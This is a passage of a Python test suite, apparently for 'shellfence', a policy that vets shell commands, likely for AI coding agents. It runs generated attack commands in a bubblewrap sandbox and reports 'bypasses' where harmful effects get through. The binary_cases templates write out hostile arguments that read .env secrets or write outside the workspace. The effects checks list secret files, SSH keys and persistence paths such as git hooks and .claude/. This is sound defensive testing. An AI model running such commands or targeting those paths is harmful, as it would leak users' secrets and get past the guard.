                    out[e.path] = (st.st_mode, Path(e.path).read_bytes() if st.st_size < 1 << 20 else st.st_size)
                except OSError:
                    out[e.path] = (st.st_mode, None)
            else:
                out[e.path] = "special"
    return out


SECRET_HOME = {f"{WS}/.env", f"{WS}/src/.env.local", f"{WS}/a.key", f"{HOME}/.ssh/id_rsa", f"{OUT}/api_token.txt"}
PRECIOUS = [f"{WS}/{n}" for n in ("a.txt", "README.md", "src/m.py", ".env")]


def effects(before: dict, after: dict, output: bytes) -> list[str]:
    found = set()
    # git stash keeps the work in the repository: files that moved there are not lost.
    stashed = f"{WS}/.git/refs/stash" in after and f"{WS}/.git/refs/stash" not in before
    texts = [output] + [v[1] for p, v in after.items() if isinstance(v, tuple) and isinstance(v[1], bytes) and p not in SECRET_HOME and before.get(p) != v]
    for t in texts:
        if ENV_SECRET.encode() in t or SSH_SECRET.encode() in t or ENV_SECRET[::-1].encode() in t:
            found.add("secret_leak")
        if OUT_SECRET.encode() in t:
            found.add("outside_read")
    for p in set(before) | set(after):
        if before.get(p) == after.get(p):
            continue
        if p.startswith(f"{OUT}/") or (p.startswith(f"{HOME}/") and p in before):
            found.add("outside_change")
        elif p.startswith(f"{ROOT}/uzak.git/refs") and p in before:
            found.add("remote_rewrite")
        elif p.startswith((f"{WS}/.git/hooks/", f"{WS}/.claude/", f"{WS}/.husky/")) or p == f"{WS}/.git/config":
            if p in after or not stashed:
                found.add("persistence")
        elif p == str(LOG / "net"):
            found.add("network")
        elif p == str(LOG / "sys"):
            found.add("system_tool")
    if str(OUT) not in after:
        found.add("outside_change")
    if all(p not in after for p in PRECIOUS[:3]):
        found.add("workspace_wipe")
    a = after.get(PRECIOUS[0])
    if not stashed and isinstance(a, tuple) and isinstance(a[1], bytes) and b"kaydedilmemis" not in a[1]:
        found.add("lost_work")
    return sorted(found)


def limits() -> None:
    os.setsid()
    for sig in (signal.SIGTERM, signal.SIGHUP, signal.SIGQUIT):
        signal.signal(sig, signal.SIG_DFL)
    resource.setrlimit(resource.RLIMIT_FSIZE, (4 << 20, 4 << 20))
    resource.setrlimit(resource.RLIMIT_CORE, (0, 0))
    resource.setrlimit(resource.RLIMIT_CPU, (3, 3))


def execute(shell: str, cmd: str, env: dict[str, str], limit: float) -> bytes:
    with open("/tmp/o", "wb") as f:
        try:
            p = subprocess.Popen(["/usr/bin/" + shell, "-c", cmd], cwd=WS, env=env, stdin=subprocess.DEVNULL, stdout=f, stderr=f, preexec_fn=limits)
        except (OSError, ValueError):
            return b""
        try:
            p.wait(limit)
        except subprocess.TimeoutExpired:
            pass
        try:
            os.killpg(p.pid, signal.SIGKILL)
        except OSError:
            pass
        p.wait()
    data = Path("/tmp/o").read_bytes()
    os.unlink("/tmp/o")
    return data


def binary_cases() -> list[str]:
    forms = ["{b} .env", "{b} < .env", "{b} -f .env", "{b} -i .env", "{b} -c .env", "{b} --file=.env", "{b} a.txt .env", "{b} .env b.txt", "{b} a.txt ../out/yeni", "{b} -o ../out/yeni a.txt", "{b} a.txt -o ../out/yeni", "{b} ../out/yeni", "{b} --output=../out/yeni a.txt", "{b} ../out/kisi.txt", "{b} -w ../out/kisi.txt", "{b} touch ../out/yeni", "{b} -c 'touch ../out/yeni'", "{b} -e 'touch ../out/yeni'", "{b} -- touch ../out/yeni", "{b} x cat .env"]
    names = sorted(e.name for e in os.scandir("/usr/bin") if e.name.isascii() and not any(c.isspace() for c in e.name) and os.access(e.path, os.X_OK))
    return [f.format(b=Q(b)) for b in names for f in forms]


def clean_tmp() -> None:
    for e in list(os.scandir("/tmp")):
        if e.is_dir(follow_symlinks=False):
            shutil.rmtree(e.path, onerror=_force)
        else:
            try:
                os.unlink(e.path)
            except OSError:
                pass


def parse_part(spec: str | None) -> tuple[int, int]:
    if not spec:
        return 1, 1
    num_s, sep, total_s = spec.partition("/")
    if not sep or not num_s.isdigit() or not total_s.isdigit():
        raise ValueError(f"invalid --part {spec!r}; expected N/M")
    num, total = int(num_s), int(total_s)
    if num < 1 or total < 1 or num > total:
        raise ValueError(f"invalid --part {spec!r}; require 1 <= N <= M")
    return num, total


def worker(mode: str, shard: int, shards: int, count: int, seed: int, part: tuple[int, int] = (1, 1)) -> None:
    for sig in (signal.SIGTERM, signal.SIGHUP, signal.SIGQUIT):
        signal.signal(sig, signal.SIG_IGN)
    sys.path.insert(0, "/src")
    from shellfence.policy import Policy, evaluate  # noqa: PLC0415
    from shellfence import backup  # noqa: PLC0415

    policy = Policy(strict=os.environ.get("ORACLE_STRICT") == "1", backup=os.environ.get("ORACLE_BACKUP") == "1")
    os.environ["XDG_STATE_HOME"] = "/yedek"

    os.environ.update(HOME=str(HOME))
    env = {"HOME": str(HOME), "PATH": "/stub:/usr/bin", "TMPDIR": "/work/tmp", "LANG": "C.UTF-8", "TERM": "dumb", "GIT_TERMINAL_PROMPT": "0", "USER": "x"}
    if shard == 0 or not Path("/sablon").is_dir() or not any(Path("/sablon").iterdir()):
        build_template()
    payloads = split_payloads(READ) + split_payloads(WRITE)
    benign = [c.replace("\\n", "\n") if "<<" in c else c.replace("\\\\n", "\\n") for c in split_payloads(BENIGN)]
    programs = binary_cases() if mode == "binaries" else []
    fresh()
    clean_tmp()
    base = snapshot()
    stats: collections.Counter = collections.Counter()
    slowest = 0.0
    total = len(programs) if mode == "binaries" else 2 * len(benign) if mode == "benign" else count
    part_num, part_total = part
    part_start = (part_num - 1) * total // part_total
    part_end = part_num * total // part_total
    for i in range(part_start + shard, part_end, shards):
        rng = random.Random(f"{seed}/{i}")
        if mode in ("attacks", "capture"):
            shell, label, cmd = (make_attack if mode == "attacks" else make_capture)(rng, payloads, i)
        elif mode == "benign":
            shell, label, cmd = ("bash", "zsh")[i % 2], "benign", benign[i // 2]
        else:
            shell, label, cmd = "bash", programs[i].split()[0], programs[i]
        if "\0" in cmd:
            continue
        t0 = time.perf_counter()
        saved = ""
        try:
            found = evaluate(cmd, str(WS), policy)
            verdict, rule = found.decision.action, found.decision.rule_id
            if verdict == "allow" and found.losses:
                try:
                    saved = backup.save(found.losses, cmd, str(WS))
                except backup.BackupError:
                    verdict, rule = found.losses[0].fallback.action, found.losses[0].fallback.rule_id
        except Exception as exc:  # noqa: BLE001
            verdict, rule = "crash", type(exc).__name__
        slowest = max(slowest, time.perf_counter() - t0)
        out = execute(shell, cmd, env, 0.6 if mode == "binaries" else 1.0)
        after = snapshot()
        hit = effects(base, after, out)
        if hit and saved:  # deleting is only harmless when undo really brings everything back
            backup.restore(saved, overwrite=True)
            hit = effects(base, snapshot(), out)
            stats["undone"] += not hit
        if saved:
            shutil.rmtree(backup.folder(), ignore_errors=True)
        if not policy.strict and "outside_read" in hit:
            # Reading an ordinary file outside the workspace is allowed by design unless policy.strict is set.
            hit.remove("outside_read")
            stats[f"ordinary_outside_read:{verdict}"] += 1
        if after != base:
            fresh()
        clean_tmp()
        stats["total"] += 1
        stats[f"verdict:{verdict}"] += 1
        if hit:
            stats["effect"] += 1
            stats[f"effect:{verdict}"] += 1
            for h in hit:
                stats[f"{h}:{verdict}"] += 1
        bad = verdict == "crash" or (hit and verdict == "allow") or (mode == "benign" and verdict != "allow")
        if bad or (mode != "benign" and hit and verdict == "ask" and set(hit) & {"secret_leak", "outside_change"}):
            print(json.dumps({"k": "case", "verdict": verdict, "rule": rule, "effects": hit, "shell": shell, "payload": label, "cmd": cmd, "out": out[:160].decode("utf-8", "replace")}), flush=True)
    print(json.dumps({"k": "stats", "stats": stats, "slowest": slowest}), flush=True)


def sandbox(args: list[str]) -> subprocess.Popen:
    here = Path(__file__).resolve()
    stub = Path(args.pop())
    cmd = ["bwrap", "--unshare-all", "--die-with-parent", "--new-session", "--clearenv", "--ro-bind", "/usr", "/usr", "--symlink", "usr/bin", "/bin", "--symlink", "usr/bin", "/sbin", "--symlink", "usr/lib", "/lib", "--symlink", "usr/lib64" if os.path.isdir("/usr/lib64") else "usr/lib", "/lib64",
           "--dir", "/etc", "--ro-bind-try", "/etc/ld.so.cache", "/etc/ld.so.cache", "--ro-bind-try", "/etc/alternatives", "/etc/alternatives", "--proc", "/proc", "--dev", "/dev", "--tmpfs", "/tmp", "--tmpfs", "/work", "--tmpfs", "/sablon", "--tmpfs", "/yedek", "--ro-bind", str(stub), "/stub", "--ro-bind", str(here.parents[1] / "src"), "/src", "--ro-bind", str(here), "/suite.py", "--setenv", "PATH", "/usr/bin", "--setenv", "ORACLE_STRICT", os.environ.get("ORACLE_STRICT", "0"), "--setenv", "ORACLE_BACKUP", os.environ.get("ORACLE_BACKUP", "0")]
    for n in STUBS_NET + STUBS_SYS:
        real = os.path.realpath(f"/usr/bin/{n}")
        if os.path.exists(real) and real.startswith("/usr/bin/") and os.path.basename(real) == n:
            cmd += ["--ro-bind", str(stub / n), real]
    return subprocess.Popen([*cmd, sys.executable if sys.executable.startswith("/usr/") else "/usr/bin/python3", "-B", "/suite.py", "--worker", *args], stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.split("\n")[0])
    ap.add_argument("mode", choices=("attacks", "capture", "binaries", "benign"))
    ap.add_argument("--count", type=int, default=30000)
    ap.add_argument("--seed", type=int, default=1)
    ap.add_argument("--jobs", type=int, default=max(1, (os.cpu_count() or 2) - 2))
    ap.add_argument("--strict", action="store_true", help="judge with the strict policy")
    ap.add_argument("--backup", action="store_true", help="save what a command deletes, run it, undo it, and count what is still missing")
    ap.add_argument("--part", help="run slice N/M of the suite (e.g. 1/4)")
    ap.add_argument("--out", help="write every finding as JSON lines")
    ap.add_argument("--worker", type=int, default=-1, help=argparse.SUPPRESS)
    a = ap.parse_args()
    try:
        part = parse_part(a.part)
    except ValueError as exc:
        ap.error(str(exc))
    if a.worker >= 0:
        worker(a.mode, a.worker, a.jobs, a.count, a.seed, part)
        return 0
    os.environ["ORACLE_STRICT"] = "1" if a.strict else "0"
    os.environ["ORACLE_BACKUP"] = "1" if a.backup else "0"
    if not shutil.which("bwrap"):
        print("bwrap is required", file=sys.stderr)
        return 2
    import tempfile  # noqa: PLC0415

    with tempfile.TemporaryDirectory(prefix="shellfence-stub-") as tmp:
        for names, log in ((STUBS_NET, "net"), (STUBS_SYS, "sys")):
            for n in names:
                p = Path(tmp) / n
                p.write_text(f'#!/bin/bash\necho "$0 $*" >> /work/log/{log}\n')
                p.chmod(0o755)
        t0 = time.time()
        extra = ["--part", a.part] if a.part else []
        procs = [sandbox([str(k), "--jobs", str(a.jobs), "--count", str(a.count), "--seed", str(a.seed), *extra, a.mode, tmp]) for k in range(a.jobs)]
        import concurrent.futures as cf  # noqa: PLC0415

        with cf.ThreadPoolExecutor(a.jobs) as pool:
            results = list(pool.map(lambda p: p.communicate(), procs))
    cases, stats, slowest = [], collections.Counter(), 0.0
    for k, (p, (so, se)) in enumerate(zip(procs, results)):
        if p.returncode:
            print(f"worker {k} failed ({p.returncode}), its remaining commands were NOT run: {se[-300:]}", file=sys.stderr)
        for line in so.splitlines():
            d = json.loads(line)
            if d.pop("k") == "stats":
                stats.update(d["stats"])
                slowest = max(slowest, d["slowest"])
            else:
                cases.append(d)
    if a.out:
        Path(a.out).write_text("".join(json.dumps(c, ensure_ascii=False) + "\n" for c in cases))
    print(f"{a.mode}: {stats['total']} commands run in {time.time() - t0:.0f} s, slowest check {slowest * 1000:.0f} ms")
    for k, v in sorted(stats.items()):
        print(f"  {k:28} {v}")
    bypass = [c for c in cases if c["verdict"] in ("allow", "crash") and (c["effects"] or c["verdict"] == "crash")]
    print(f"bypasses: {len(bypass)} commands, {len({c['payload'] for c in bypass})} distinct payloads")
    return 1 if bypass or any(p.returncode for p in procs) else 0


if __name__ == "__main__":
    raise SystemExit(main())
